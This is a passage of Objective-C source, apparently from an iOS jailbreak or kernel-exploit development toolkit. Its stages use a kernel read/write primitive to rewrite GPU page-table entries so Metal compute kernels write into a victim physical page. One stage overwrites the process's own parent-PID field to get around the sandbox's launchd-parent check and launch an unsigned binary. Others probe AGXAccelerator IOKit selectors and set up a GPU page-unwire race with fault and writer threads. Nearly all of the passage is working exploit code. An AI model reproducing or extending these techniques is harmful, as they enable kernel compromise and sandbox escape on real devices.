            NSString *srcW = @"#include <metal_stdlib>\nusing namespace metal;\n"
              "kernel void w(device ulong* o[[buffer(0)]], constant ulong &v[[buffer(1)]], constant uint &ix[[buffer(2)]], uint g[[thread_position_in_grid]]){ if(g==0) o[ix] = v; }\n";
            NSError *errW = nil;
            id<MTLLibrary> libW = [dev newLibraryWithSource:srcW options:nil error:&errW];
            id<MTLComputePipelineState> psoW = libW ? [dev newComputePipelineStateWithFunction:[libW newFunctionWithName:@"w"] error:&errW] : nil;
            PLog(@"F84 psoW=%p err=%s", psoW, errW ? errW.localizedDescription.UTF8String : "-");
            if (psoW && B) {
                uint64_t ONE = 1; uint32_t IX0 = 0;
                id<MTLCommandBuffer> cb = [q commandBuffer];
                id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                [en setComputePipelineState:psoW];
                [en setBuffer:B offset:0 atIndex:0];
                [en setBytes:&ONE length:8 atIndex:1];
                [en setBytes:&IX0 length:4 atIndex:2];
                [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                [en endEncoding];
                [cb commit]; [cb waitUntilCompleted];
                PLog(@"F84 warmup commit status=%ld", (long)cb.status);
            }
            RawRead(0xfffffe000b80ec48ULL + slide, &TTBAT3, 8);
            PLog(@"F84 TTBAT2=%#llx", TTBAT3);
            const uint32_t IDX_T = 3048;   // page1 offset 8000 -> victim entry 1000
            int gpuWrote = 0, restored = 0, nsl = 0;
            for (int sl = 4; sl < 64 && !gpuWrote; ++sl) {
                uint64_t d0 = 0;
                BOOL okd = RawRead(TTBAT3 + (uint64_t)sl * 16, &d0, 8);
                if (!okd || !(d0 & 1)) continue;
                nsl++;
                uint64_t root = d0 & 0x3FFFFFFC000ULL;
                if (nsl <= 12) PLog(@"F84 sl=%d d0=%016llx root=%#llx", sl, d0, root);
                if (!root || root >= guard) continue;
                uint64_t bl0=(bgva>>36)&0x7ff, bl1=(bgva>>25)&0x7ff, bl2=(bgva>>14)&0x7ff;
                uint64_t be0=0, be1=0, be2=0;
                RawRead(root + delta + bl0*8ULL, &be0, 8);
                if (nsl <= 12) PLog(@"F84 sl=%d be0=%016llx l0=%llu", sl, be0, bl0);
                uint64_t p1 = be0 & tm;
                if ((be0&3)!=3 || !p1 || p1>=guard) continue;
                RawRead(p1 + delta + bl1*8ULL, &be1, 8);
                if (nsl <= 12) PLog(@"F84 sl=%d be1=%016llx l1=%llu", sl, be1, bl1);
                uint64_t p2 = be1 & tm;
                if ((be1&3)!=3 || !p2 || p2>=guard) continue;
                RawRead(p2 + delta + bl2*8ULL, &be2, 8);
                if (nsl <= 12) PLog(@"F84 sl=%d be2=%016llx l2=%llu", sl, be2, bl2);
                if ((be2&3)!=3) continue;
                uint64_t l3pn = p2 >> 14;
                uint64_t l3fte = 0xfffffdf000000000ULL + (l3pn - 0x4001293ULL) * 16ULL;
                uint64_t l3w[2]; memset(l3w, 0, sizeof l3w);
                RawRead(l3fte, l3w, 16);
                unsigned l3type = (unsigned)((l3w[0] >> 16) & 0xff);
                unsigned l3rd = (unsigned)(l3w[1] & 0xffffffff), l3wx = (unsigned)((l3w[1] >> 32) & 0xffffffff);
                uint64_t p1fte = 0xfffffdf000000000ULL + ((p1 >> 14) - 0x4001293ULL) * 16ULL;
                uint64_t p1w[2]; memset(p1w, 0, sizeof p1w);
                RawRead(p1fte, p1w, 16);
                PLog(@"F84 slot=%d root=%#llx be0=%016llx be1=%016llx be2=%016llx p2=%#llx l3type=%u rd=%u wx=%u p1type=%u",
                     sl, root, be0, be1, be2, p2, l3type, l3rd, l3wx,
                     (unsigned)((p1w[0] >> 16) & 0xff));
                if (l3type != 11 && !(l3type == 24 && getenv("F84_ALLOW24") != NULL)) continue;
                uint64_t l2b = ((bgva + 16384ULL) >> 14) & 0x7ff;
                uint64_t be2b = 0;
                RawRead(p2 + delta + l2b*8ULL, &be2b, 8);
                PLog(@"F84 slot=%d l2b=%llu be2b=%016llx", sl, l2b, be2b);
                uint64_t newLeaf = (be2 & ~0x0000FFFFFFC000ULL) | (vpa[0] & 0x0000FFFFFFC000ULL);
                int wh = krw_kwrite64_observed(p2 + delta + l2b*8ULL, newLeaf);
                uint64_t bchk = 0; RawRead(p2 + delta + l2b*8ULL, &bchk, 8);
                PLog(@"F84 slot=%d wh=%d newLeaf=%016llx chk=%016llx", sl, wh, newLeaf, bchk);
                if (bchk != newLeaf) continue;
                if (psoW && B) {
                    uint64_t MV = MARK; uint32_t IXT = IDX_T;
                    id<MTLCommandBuffer> cb = [q commandBuffer];
                    id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                    [en setComputePipelineState:psoW];
                    [en setBuffer:B offset:0 atIndex:0];
                    [en setBytes:&MV length:8 atIndex:1];
                    [en setBytes:&IXT length:4 atIndex:2];
                    [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                    [en endEncoding];
                    [cb commit]; [cb waitUntilCompleted];
                    PLog(@"F84 slot=%d GPU commit status=%ld", sl, (long)cb.status);
                }
                usleep(2000);
                uint64_t e1000 = 0;
                RawRead(vpa[0] + delta + 1000ULL*8ULL, &e1000, 8);
                PLog(@"F84 slot=%d entry1000_after=%016llx (mark %016llx)", sl, e1000, MARK);
                if (e1000 == MARK) {
                    gpuWrote = 1;
                    if (psoW && B) {
                        uint64_t ZERO = 0; uint32_t IXT = IDX_T;
                        id<MTLCommandBuffer> cb = [q commandBuffer];
                        id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                        [en setComputePipelineState:psoW];
                        [en setBuffer:B offset:0 atIndex:0];
                        [en setBytes:&ZERO length:8 atIndex:1];
                        [en setBytes:&IXT length:4 atIndex:2];
                        [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                        [en endEncoding];
                        [cb commit]; [cb waitUntilCompleted];
                    }
                    usleep(2000);
                    uint64_t e1000b = 0;
                    RawRead(vpa[0] + delta + 1000ULL*8ULL, &e1000b, 8);
                    PLog(@"F84 restore entry1000=%016llx", e1000b);
                    restored = (e1000b == 0);
                }
                krw_kwrite64_observed(p2 + delta + l2b*8ULL, be2b);
                uint64_t bchk2 = 0; RawRead(p2 + delta + l2b*8ULL, &bchk2, 8);
                PLog(@"F84 slot=%d leafRestored=%016llx ok=%d", sl, bchk2, bchk2 == be2b);
            }
            PLog(@"F84 RESULT gpuWrote=%d restored=%d nsl=%d", gpuWrote, restored, nsl);
            FTE29("post");
            PLog(@"FORGE29 done");
            PLog(@"STAGE3_UNPIN32 done");
            UATWriteReport(@"stage3_unpin32.log");
            exit(0);
        }
    });
}
__attribute__((constructor(138)))
static void Stage3Unpin32Ctor(void){ Stage3Unpin32Entry(); }


// ============================================================================
// SEL11_ABI: retry sel 11 with the corrected ABI (scalarIn {rid, mode} +
// scalarOut=1, outStructSize=0) per rowanwang67 2026-12-31 real-device report.
// ============================================================================
static void Sel11AbiEntry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--sel11-abi") == 0) hit = YES;
    if (!hit && getenv("SEL11_ABI") != NULL) hit = YES;
    if (!hit) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"SEL11_ABI begin pid=%d", getpid());
            UATWriteReport(@"sel11_abi.log");
            io_service_t svc = IOServiceGetMatchingService(kIOMainPortDefault,
                                                           IOServiceMatching("AGXAccelerator"));
            io_connect_t conn = 0;
            kern_return_t kr = svc ? IOServiceOpen(svc, mach_task_self(), 1, &conn) : -1;
            PLog(@"IOServiceOpen ct=1 kr=0x%x conn=%u", kr, conn);
            if (kr != KERN_SUCCESS || !conn) exit(1);
            uint8_t rIn[0x100] = {0};
            const uint8_t bb[] = {0x00,0,0,0,0,0,0,0, 1,0,1,0,1,0,0,0, 1,1,0,1,0x30,0x04};
            memcpy(rIn, bb, sizeof(bb));
            uint64_t sz = 0x40000;
            *(uint64_t*)(rIn+0x20) = 0x2000000000ULL;
            *(uint64_t*)(rIn+0x28) = sz;
            *(uint64_t*)(rIn+0x38) = sz; *(uint64_t*)(rIn+0x40) = sz; *(uint64_t*)(rIn+0x48) = sz;
            uint8_t rOut[0x200] = {0}; size_t os = 0x200;
            kern_return_t kr8 = IOConnectCallMethod(conn, 8, NULL, 0, rIn, 0x100, NULL, NULL, rOut, &os);
            uint64_t gva = *(uint64_t*)rOut, cpu = *(uint64_t*)(rOut+8);
            uint32_t rid = *(uint32_t*)(rOut+0x24);
            PLog(@"sel8 kr=0x%x gva=%#llx cpu=%#llx rid=%u", kr8, gva, cpu, rid);
            if (!rid) exit(2);
            for (uint64_t mode = 1; mode <= 6; ++mode) {
                uint64_t si[2] = {rid, mode};
                uint64_t so = 0; size_t soCnt = 1;
                kern_return_t k11 = IOConnectCallMethod(conn, 11, si, 2, NULL, 0,
                                                        &so, &soCnt, NULL, NULL);
                PLog(@"sel11 scalarIn{rid,%llu} scalarOut1: kr=0x%x out=%llu cnt=%zu%s",
                     (unsigned long long)mode, k11, (unsigned long long)so, soCnt,
                     (k11 == KERN_SUCCESS) ? "  <== ACCEPTED" : "");
            }
            uint32_t sIn8[2] = {rid, 5};
            uint64_t so2 = 0; size_t soCnt2 = 1;
            kern_return_t k11b = IOConnectCallMethod(conn, 11, NULL, 0, sIn8, 8,
                                                     &so2, &soCnt2, NULL, NULL);
            PLog(@"sel11 structIn8{rid,5} scalarOut1: kr=0x%x out=%llu cnt=%zu",
                 k11b, (unsigned long long)so2, soCnt2);
            PLog(@"SEL11_ABI done");
            exit(0);
        }
    });
}
__attribute__((constructor(139)))
static void Sel11AbiCtor(void){ Sel11AbiEntry(); }


// ============================================================================
// PPID_SPAWN (v107): data-only test of the sandbox execve launchd-parent gate.
// The sandbox hook kills <unsigned> children whose parent is not launchd.
// Hypothesis: the check reads the parent proc's ppid field (writable struct
// proc, not RO).  Probe: locate our proc, find the u32 equal to getppid(),
// write 1 (launchd) with krw_kwrite64_exact (aligned qword preserving other
// bytes), then posix_spawn an unsigned helper and observe the wait status.
// Restore the field afterwards.
// ============================================================================
static void PpidSpawnEntry(void)
{
    int argc = *_NSGetArgc(); char **argv = *_NSGetArgv();
    BOOL hit = NO;
    for (int i = 1; i < argc; ++i)
        if (strcmp(argv[i], "--ppid-spawn") == 0) hit = YES;
    if (!hit && getenv("PPID_SPAWN") != NULL) hit = YES;
    if (!hit) return;
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            PLog(@"PPID_SPAWN begin pid=%d ppid=%d uid=%d", getpid(), getppid(), getuid());
            EnsureKernelcache();
            if (!EnsureKRW()) { PLog(@"PPID_SPAWN krw fail"); exit(3); }
            KRWInfo info = krw_info();
            BOOL session = info.bulkReadWindowSize != 0 &&
                krw_kread_bulk_session_begin() == KRWStatusOK;
            uint64_t head = 0;
            if (!KReadPtr(gExecLayout.allproc + info.kernelSlide, &head)) { PLog(@"allproc fail"); exit(4); }
            int32_t selfPid = getpid(), ppid = getppid();
            uint64_t selfProc = 0, proc = head;
            for (unsigned w = 0; proc && w < 4096; ++w) {
                int32_t pid = -1; uint64_t nxt = 0;
                if (!KRead(proc + gExecLayout.procPidOffset, &pid, 4)) break;
                if (pid == selfPid) { selfProc = proc; break; }
                if (!KReadPtr(proc, &nxt)) break;
                proc = Canon47(nxt);
            }
            PLog(@"PPID_SPAWN selfProc=%#llx ppid=%d", selfProc, ppid);
            if (!selfProc) exit(5);
            // scan first 0x400 bytes of proc for u32 == ppid
            uint32_t buf[0x400/4]; memset(buf, 0, sizeof buf);
            KRead(selfProc, buf, sizeof buf);
            int found = -1; int nfound = 0;
            for (int off = 0; off < 0x400; off += 4) {
                if (buf[off/4] == (uint32_t)ppid) { nfound++; PLog(@"PPID_SPAWN cand off=%#x val=%u", off, buf[off/4]); if (found < 0) found = off; }
            }
            PLog(@"PPID_SPAWN scan found=%d nfound=%d", found, nfound);
            if (found >= 0) {
                // write 1 into that u32 using qword exact write preserving neighbours
                uint64_t addr = selfProc + (uint64_t)found;
                uint64_t q = 0; KRead(addr & ~7ULL, &q, 8);
                unsigned sh = (unsigned)((addr & 7) * 8);
                uint64_t nq = (q & ~(0xffffffffULL << sh)) | ((uint64_t)1 << sh);
                int wr = krw_kwrite64_exact(addr & ~7ULL, nq);
                uint32_t back = 0; KRead(addr, &back, 4);
                PLog(@"PPID_SPAWN write rc=%d addr=%#llx back=%u (want 1)", wr, addr, back);
                // spawn an unsigned helper and observe
                NSString *bundleBin = [NSBundle.mainBundle.bundlePath stringByAppendingPathComponent:@"jbtool-dev"];
                chmod(bundleBin.fileSystemRepresentation, 0755);
                char *av[] = { (char *)bundleBin.fileSystemRepresentation, (char *)"-test", NULL };
                pid_t cpid = -1; int rc = posix_spawn(&cpid, bundleBin.fileSystemRepresentation, NULL, NULL, av, environ);
                int wst = 0;
                if (rc == 0) { for (int k = 0; k < 40; ++k) { if (waitpid(cpid, &wst, WNOHANG) == cpid) break; usleep(50000); } }
                PLog(@"PPID_SPAWN spawn rc=%d pid=%d wst=%#x sig=%d exited=%d code=%d",
                     rc, cpid, wst, WIFSIGNALED(wst) ? WTERMSIG(wst) : 0, WIFEXITED(wst), WIFEXITED(wst) ? WEXITSTATUS(wst) : -1);
                // restore
                krw_kwrite64_exact(addr & ~7ULL, q);
                uint32_t back2 = 0; KRead(addr, &back2, 4);
                PLog(@"PPID_SPAWN restore back=%u", back2);
            }
            if (session) krw_kread_bulk_session_end();
            PLog(@"PPID_SPAWN done");
            exit(0);
        }
    });
}
__attribute__((constructor(140)))
static void PpidSpawnCtor(void){ PpidSpawnEntry(); }

// ================= V122: clean GPU-writer retype lifecycle matrix =================
#include <IOKit/IOKitLib.h>
static uint64_t V122RecoveryCount(void)
{
    io_service_t acc = IOServiceGetMatchingService(kIOMainPortDefault, IOServiceMatching("AGXAcceleratorG18P"));
    if (!acc) return (uint64_t)-1;
    uint64_t rc = (uint64_t)-1;
    CFTypeRef ref = IORegistryEntryCreateCFProperty(acc, CFSTR("PerformanceStatistics"), kCFAllocatorDefault, 0);
    if (ref && CFGetTypeID(ref) == CFDictionaryGetTypeID()) {
        CFNumberRef n = (CFNumberRef)CFDictionaryGetValue((CFDictionaryRef)ref, CFSTR("recoveryCount"));
        if (n && CFGetTypeID(n) == CFNumberGetTypeID()) CFNumberGetValue(n, kCFNumberSInt64Type, &rc);
        CFRelease(ref);
    }
    IOObjectRelease(acc);
    return rc;
}

static volatile int g_v122frun = 0;
static volatile int g_v122wrun = 0;
static volatile int g_v122wmode = 0;  // 0 = short cb every usleep, 1 = long cb pipelined (max 4 inflight)
static volatile long g_v122wcnt = 0;
static volatile long g_v122cbd = 0;
static void *g_v122keepMap[6] = {0};
static size_t g_v122keepSpan = (size_t)4 << 30;
static id<MTLDevice> g_v122dev;
static id<MTLCommandQueue> g_v122wq;
static id<MTLComputePipelineState> g_v122pso;      // wrD (short constant write)
static id<MTLComputePipelineState> g_v122psoLong;  // wrLong (atomic loop)
static id<MTLBuffer> g_v122arg;                   // single pointer slot (8B)
static NSMutableArray *g_v122badHold = nil;
static NSMutableArray *g_v122poolKeepAll = nil;      // hold bad non-unwiring buffers so Metal LIFO cannot recycle them

static void *V122FaultThread(void *arg)
{
    int tid = (int)(intptr_t)arg;
    const size_t span = (size_t)4 << 30;
    const size_t stride = (size_t)0x2000000;
    void *lastP = NULL;
    while (g_v122frun) {
        void *p = mmap(NULL, span, PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANON | MAP_NORESERVE, -1, 0);
        if (p == MAP_FAILED) { usleep(500); continue; }
        volatile char *b = (volatile char *)p;
        for (size_t off = 0; off < span && g_v122frun; off += stride)
            b[off] = (char)(0x41 + tid);
        usleep(20000);
        if (!g_v122frun) { lastP = p; break; }
        munmap(p, span);
    }
    if (lastP) {
        for (int i = 0; i < 6; ++i) {
            if (!g_v122keepMap[i]) { g_v122keepMap[i] = lastP; break; }
        }
    }
    return NULL;
}

static void *V122WriterThread(void *arg)
{
    (void)arg;
    int us = 100;
    const char *e = getenv("V122_WR_USLEEP"); if (e) us = atoi(e);
    int mode = g_v122wmode;
    long sub = 0, doneBase = 0;
    @autoreleasepool {
        while (g_v122wrun) {
            if (mode == 0) {
                @autoreleasepool {
                    if (!g_v122arg || !g_v122pso || !g_v122wq) break;
                    id<MTLCommandBuffer> cb = [g_v122wq commandBuffer];
                    id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                    [en setComputePipelineState:g_v122pso];
                    [en setBuffer:g_v122arg offset:0 atIndex:0];
                    [en dispatchThreads:MTLSizeMake(2048,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                    [en endEncoding];
                    [cb commit];
                    g_v122wcnt++;
                    if (us > 0) usleep((useconds_t)us);
                }
            } else {
                @autoreleasepool {
                    if (!g_v122arg || !g_v122psoLong || !g_v122wq) break;
                    if (sub - g_v122cbd >= 4) { usleep(500); continue; }
                    id<MTLCommandBuffer> cb = [g_v122wq commandBuffer];
                    id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                    [en setComputePipelineState:g_v122psoLong];
                    [en setBuffer:g_v122arg offset:0 atIndex:0];
                    [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                    [en endEncoding];
                    [cb addCompletedHandler:^(id<MTLCommandBuffer> _Nonnull b) { (void)b; g_v122cbd++; }];
                    [cb commit];
                    sub++; g_v122wcnt++;
                }
            }
        }
    }
    return NULL;
}

static int V122CountMarker(id<MTLBuffer> vic, uint64_t m)
{
    int c = 0;
    for (int i = 0; i < 2048; ++i) if (((uint64_t *)vic.contents)[i] == m) c++;
    return c;
}

static int V122PrimePerm(id<MTLDevice> dev, id<MTLBuffer> vic, uint64_t gva,
                         id<MTLComputePipelineState> psoP, id<MTLBuffer> argb)
{
    int a = 0;
    id<MTLCommandQueue> pq = [dev newCommandQueue];
    @autoreleasepool {
        memset(vic.contents, 0x11, 16384);
        *(uint64_t *)((uint8_t *)argb.contents) = gva;
        @autoreleasepool {
            id<MTLCommandBuffer> cb = [pq commandBuffer];
            id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
            [en setComputePipelineState:psoP];
            [en setBuffer:argb offset:0 atIndex:0];
            [en dispatchThreads:MTLSizeMake(2048,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
            [en endEncoding];
            [cb commit]; [cb waitUntilCompleted];
        }
        a = V122CountMarker(vic, 0xAAAA1111AAAA1111ULL);
    }
    pq = nil;
    return a;
}

static void V122RunAll(uint64_t slide, uint64_t delta, uint32_t firstPnum, uint64_t pagesPtr)
{
    const uint64_t tm = 0x0000ffffffffc000ULL;
    const uint64_t guard = 0x10300000000ULL;
    size_t rampTotal = 0;
    for (int k = 0; k < 12; ++k) {
        size_t chunk = 128ULL << 20;
        void *m = mmap(NULL, chunk, PROT_READ|PROT_WRITE, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0);
        if (m != MAP_FAILED) { memset(m, 0x5a, chunk); rampTotal += chunk; }
    }
    id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
    NSError *e = nil;
    NSString *srcK = @"#include <metal_stdlib>\nusing namespace metal;\n"
      "kernel void k(device ulong* o[[buffer(0)]], uint g[[thread_position_in_grid]]){ if(g==0) o[0] ^= 0x1; }\n";
    id<MTLLibrary> libK = [dev newLibraryWithSource:srcK options:nil error:&e];
    id<MTLComputePipelineState> psoK = [dev newComputePipelineStateWithFunction:[libK newFunctionWithName:@"k"] error:&e];

    NSString *srcW = @"#include <metal_stdlib>\nusing namespace metal;\n"
      "struct Args { device ulong* p; };\n"
      "kernel void wrD(device Args& a [[buffer(0)]], uint g[[thread_position_in_grid]]){ a.p[g]=0xDEADBEEFCAFEBABEULL; }\n"
      "kernel void wrP(device Args& a [[buffer(0)]], uint g[[thread_position_in_grid]]){ a.p[g]=0xAAAA1111AAAA1111ULL; }\n"
      "kernel void wrLong(device Args& a [[buffer(0)]], uint g[[thread_position_in_grid]]){\n"
      "  volatile device ulong *vp = (volatile device ulong*)a.p;\n"
      "  for (uint k = 0; k < 40000; ++k) {\n"
      "    for (uint i = g; i < 2048; i += 64) { vp[i] = 0xDEADBEEFCAFEBABEULL; }\n"
      "  }\n"
      "}\n";
    id<MTLLibrary> libW = [dev newLibraryWithSource:srcW options:nil error:&e];
    if (!libW) PLog(@"V122 libW FAIL: %s", e.localizedDescription.UTF8String);
    id<MTLLibrary> libD = [dev newLibraryWithSource:srcW options:nil error:&e];
    id<MTLComputePipelineState> psoD = libD ? [dev newComputePipelineStateWithFunction:[libD newFunctionWithName:@"wrD"] error:&e] : nil;
    id<MTLComputePipelineState> psoP = libD ? [dev newComputePipelineStateWithFunction:[libD newFunctionWithName:@"wrP"] error:&e] : nil;
    id<MTLComputePipelineState> psoL = libW ? [dev newComputePipelineStateWithFunction:[libW newFunctionWithName:@"wrLong"] error:&e] : nil;
    if (!psoD || !psoP) { PLog(@"V122 critical psoD/psoP nil"); exit(2); }
    MTLArgumentDescriptor *d0 = [MTLArgumentDescriptor argumentDescriptor];
    d0.index = 0; d0.dataType = MTLDataTypePointer; d0.access = MTLArgumentAccessReadWrite;
    id<MTLArgumentEncoder> ae = [dev newArgumentEncoderWithArguments:@[d0]];
    NSUInteger len0 = ae ? ae.encodedLength : 0;
    id<MTLBuffer> argb = [dev newBufferWithLength:MAX(len0,(NSUInteger)64) options:MTLResourceStorageModeShared];
    {
        @autoreleasepool {
            id<MTLBuffer> dummy = [dev newBufferWithLength:64 options:MTLResourceStorageModeShared];
            [ae setArgumentBuffer:argb offset:0];
            [ae setBuffer:dummy offset:0 atIndex:0];
        }
    }
    ae = nil;
    g_v122dev = dev; g_v122pso = psoD; g_v122psoLong = psoL; g_v122arg = argb;

    // measure one wrLong cb duration (against dummy to not touch victim)
    double longMs = 0;
    if (psoL) {
        @autoreleasepool {
            id<MTLBuffer> d16 = [dev newBufferWithLength:16384 options:MTLResourceStorageModeShared];
            id<MTLCommandQueue> tq = [dev newCommandQueue];
            *(uint64_t *)argb.contents = (uint64_t)d16.gpuAddress;
            id<MTLCommandBuffer> cb = [tq commandBuffer];
            id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
            [en setComputePipelineState:psoL];
            [en setBuffer:argb offset:0 atIndex:0];
            [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
            [en endEncoding];
            uint64_t t0 = mach_absolute_time();
            [cb commit]; [cb waitUntilCompleted];
            longMs = (double)(mach_absolute_time() - t0) * 125.0 / 3.0e6 / 1000.0; // approx below (print ticks too)
            PLog(@"V122 wrLong 1 cb ticks=%llu dummyMarker=%d", (unsigned long long)(mach_absolute_time()-t0), V122CountMarker(d16, 0xDEADBEEFCAFEBABEULL));
        }
    }
    (void)longMs;
    PLog(@"V122 setup pre-ramp=%zuMB len0=%lu psoD=%p psoL=%p err=%s", rampTotal >> 20, (unsigned long)len0, psoD, psoL, e?e.localizedDescription.UTF8String:"-");

    int glist[8]; int ng = 0;
    const char *ge = getenv("V122_GROUPS");
    if (ge) {
        char *tmp = strdup(ge);
        char *s = tmp;
        while (*s && ng < 8) {
            while (*s == ' ' || *s == ',') ++s;
            if (!*s) break;
            glist[ng++] = (int)strtol(s, &s, 10);
        }
        free(tmp);
    } else { glist[0]=1; glist[1]=2; ng = 2; }
    int nRounds = 12;
    { const char *re = getenv("V122_ROUNDS"); if (re) nRounds = atoi(re); }

    for (int gi = 0; gi < ng; ++gi) {
        int grp = glist[gi];
        for (int rnd = 0, iterGuard = 0; rnd < nRounds && iterGuard < nRounds + 80; ++rnd, ++iterGuard) {
            @autoreleasepool {
                for (int i = 0; i < 6; ++i) if (g_v122keepMap[i]) { munmap(g_v122keepMap[i], g_v122keepSpan); g_v122keepMap[i] = NULL; }

                id<MTLCommandQueue> q = [dev newCommandQueue];
                // Allocate 64 buffers: exhaust Metal's user-space backing pool so cand[63]
                // is a FRESH kernel physical page (like baseline round 0, auto-unwires).
                if (!g_v122poolKeepAll) g_v122poolKeepAll = [NSMutableArray array];
                NSMutableArray *poolHold = [NSMutableArray arrayWithCapacity:128];
                for (int i = 0; i < 128; ++i) {
                    id<MTLBuffer> b = [dev newBufferWithLength:16384 options:MTLResourceStorageModeShared];
                    for (int j = 0; j < 2048; ++j) ((uint64_t *)b.contents)[j] = 0xCAFE32323232BEEFULL + (uint64_t)i;
                    [poolHold addObject:b];
                }
                @autoreleasepool {
                    id<MTLCommandBuffer> cb = [q commandBuffer];
                    for (int i = 0; i < 128; ++i) {
                        id<MTLBuffer> b = poolHold[i];
                        id<MTLComputeCommandEncoder> en = [cb computeCommandEncoder];
                        [en setComputePipelineState:psoK];
                        [en setBuffer:b offset:0 atIndex:0];
                        [en dispatchThreads:MTLSizeMake(64,1,1) threadsPerThreadgroup:MTLSizeMake(64,1,1)];
                        [en endEncoding];
                    }
                    [cb commit]; [cb waitUntilCompleted];
                }
                [g_v122poolKeepAll addObject:poolHold]; // NEVER return to Metal pool during app lifetime
                id<MTLBuffer> vics[4]; memset(vics, 0, sizeof vics);
                vics[0] = poolHold[127];   // 128th allocation = fresh kernel page
                vics[1] = poolHold[0]; vics[2] = poolHold[1]; vics[3] = poolHold[2];

                uint64_t TTBAT = 0;
                RawRead(0xfffffe000b80ec48ULL + slide, &TTBAT, 8);
                int slot = -1;
                for (int c = 63; c >= 4; --c) {
                    uint64_t d0v = 0; RawRead(TTBAT + (uint64_t)c*16, &d0v, 8);
                    if (d0v & 1) { slot = c; break; }
                }
                uint64_t gpuRootPA = 0, vpa0 = 0;
                if (slot >= 0) {
                    uint64_t d0v = 0; RawRead(TTBAT + (uint64_t)slot*16, &d0v, 8);
                    gpuRootPA = d0v & 0x3FFFFFFC000ULL;
                    uint64_t gva = (uint64_t)vics[0].gpuAddress;
                    uint64_t l0=(gva>>36)&0x7ff, l1=(gva>>25)&0x7ff, l2=(gva>>14)&0x7ff;
                    uint64_t e0=0, e1=0, e2=0;
                    RawRead(gpuRootPA + delta + l0*8, &e0, 8);
                    uint64_t p1 = e0 & tm;
                    if ((e0&3)==3 && p1 < guard) RawRead(p1 + delta + l1*8, &e1, 8);
                    uint64_t p2 = e1 & tm;
                    if ((e1&3)==3 && p2 < guard) RawRead(p2 + delta + l2*8, &e2, 8);
                    uint64_t leaf = e2 & tm;
                    if ((e2&3)==3 && leaf < guard && leaf >= 0x10000000000ULL) vpa0 = leaf;
                }
                uint64_t gva0 = (uint64_t)vics[0].gpuAddress;
                if (!vpa0) {
                    PLog(@"V122 G%d R%d SKIP no vpa0 slot=%d gva=%#llx", grp, rnd, slot, gva0);
                    for (int i=0;i<4;++i) vics[i]=nil;
                    q = nil;
                    continue;
                }
                uint64_t fpn = vpa0 >> 14;
                uint64_t fteAddr = 0xfffffdf000000000ULL + (fpn - 0x4001293ULL) * 16ULL;
                uint64_t pgAddr = pagesPtr + ((vpa0 >> 14) - firstPnum) * 0x40ULL;

                uint64_t recStart = V122RecoveryCount();
                int cA = -1;
                if (grp >= 0) {
                    cA = V122PrimePerm(dev, vics[0], gva0, psoP, argb);
                    memset(vics[0].contents, 0, 16384);
                }

                // Filter by FTE wx: wx>=2 means GMMU write mapping still attached -> never unwire.
                uint64_t fPre[2]={0}; RawRead(fteAddr, fPre, 16);
                uint32_t wxPre = (uint32_t)((fPre[1]>>32)&0xffffffff);
                uint64_t q5pre = 0, q5saved = 0;
                uint64_t tw0 = mach_absolute_time();
                for (int t = 0; t < 1800; ++t) { // up to ~20s until driver unwire completes
                    uint64_t q5 = 0; RawRead(pgAddr + 40, &q5, 8);
                    q5pre = q5;
                    if (((q5 >> 16) & 0xf) != 14) break;
                    usleep(8000);
                }
                q5saved = q5pre;
                if (((q5saved >> 16) & 0xf) == 14) {
                    if (!g_v122badHold) g_v122badHold = [NSMutableArray array];
                    if (g_v122badHold.count < 96) [g_v122badHold addObject:vics[0]]; // RETAIN bad backing
                    PLog(@"V122 G%d R%d DROP wx=%u q14 pa=%#llx -> next fresh", grp, rnd, wxPre, (unsigned long long)vpa0);
                    if (0) PLog(@"V122 G%d R%d HOLD-BAD q14 pa=%#llx cA=%d (kept in badHold=%lu) -> next fresh victim",
                         grp, rnd, (unsigned long long)vpa0, cA, (unsigned long)g_v122badHold.count);
                    for (int i=0;i<4;++i) vics[i]=nil;
                    q = nil;
                    // only count good rounds toward nRounds: decrement rnd so loop retries for fresh victim
                    rnd--;
                    continue;
                }
                unsigned long long unwTicks = mach_absolute_time() - tw0;
                uint64_t fw0[2]={0}; RawRead(fteAddr, fw0, 16);

                memset(g_v122keepMap, 0, sizeof g_v122keepMap);
                g_v122frun = 1;
                pthread_t fth[6];
                for (int t = 0; t < 6; ++t) pthread_create(&fth[t], NULL, V122FaultThread, (void *)(intptr_t)t);

                id<MTLCommandQueue> wq2 = [dev newCommandQueue];
                pthread_t wth; int wStarted = 0;
                if (grp == 1 || grp == 2) {
                    *(uint64_t *)((uint8_t *)argb.contents) = gva0;
                    g_v122wq = wq2;
                    g_v122wcnt = 0; g_v122cbd = 0;
                    g_v122wmode = (grp == 2) ? 1 : 0;
                    // grp==2 starts writer BEFORE purge so kernel pipelines straddle teardown
                    if (grp == 2) {
                        g_v122wrun = 1;
                        pthread_create(&wth, NULL, V122WriterThread, NULL);
                        wStarted = 1;
                        usleep(50000); // let pipeline build up on GPU
                    }
                }

                usleep(1000);
